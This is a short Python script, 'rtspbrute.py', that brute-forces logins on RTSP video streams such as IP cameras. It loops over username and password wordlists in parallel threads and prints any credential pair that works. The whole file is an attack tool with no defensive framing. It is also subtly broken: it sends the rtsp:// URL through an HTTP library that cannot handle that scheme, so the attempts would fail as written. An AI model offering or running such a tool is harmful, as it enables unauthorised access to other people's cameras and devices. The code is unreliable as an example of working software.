import sys
import threading
import requests
from requests.auth import HTTPDigestAuth

def usage():
    print("Usage: python rtspbrute.py <rtsp_url> <user_file> <pass_file>")
    print("Example: python rtspbrute.py rtsp://192.168.1.100:554/stream users.txt passwords.txt")
    sys.exit(1)

def read_file(filepath):
    try:
        with open(filepath, 'r') as f:
            return [line.strip() for line in f if line.strip()]
    except IOError:
        print(f"Error: Cannot open file {filepath}")
        sys.exit(1)

def try_rtsp_login(rtsp_url, username, password):
    try:
        response = requests.get(rtsp_url, auth=HTTPDigestAuth(username, password), timeout=5)
        if response.status_code == 200:
            print(f"[+] SUCCESS: {username}:{password}")
            return True
        else:
            print(f"[-] FAILED: {username}:{password}")
    except requests.RequestException:
        print(f"[!] ERROR with {username}:{password}")
    return False

def worker(rtsp_url, username, passwords):
    for password in passwords:
        if try_rtsp_login(rtsp_url, username, password):
            break

def main():
    if len(sys.argv) != 4:
        usage()

    rtsp_url = sys.argv[1]
    user_file = sys.argv[2]
    pass_file = sys.argv[3]

    usernames = read_file(user_file)
    passwords = read_file(pass_file)

    threads = []

    for username in usernames:
        t = threading.Thread(target=worker, args=(rtsp_url, username, passwords))
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

if __name__ == "__main__":
    main()

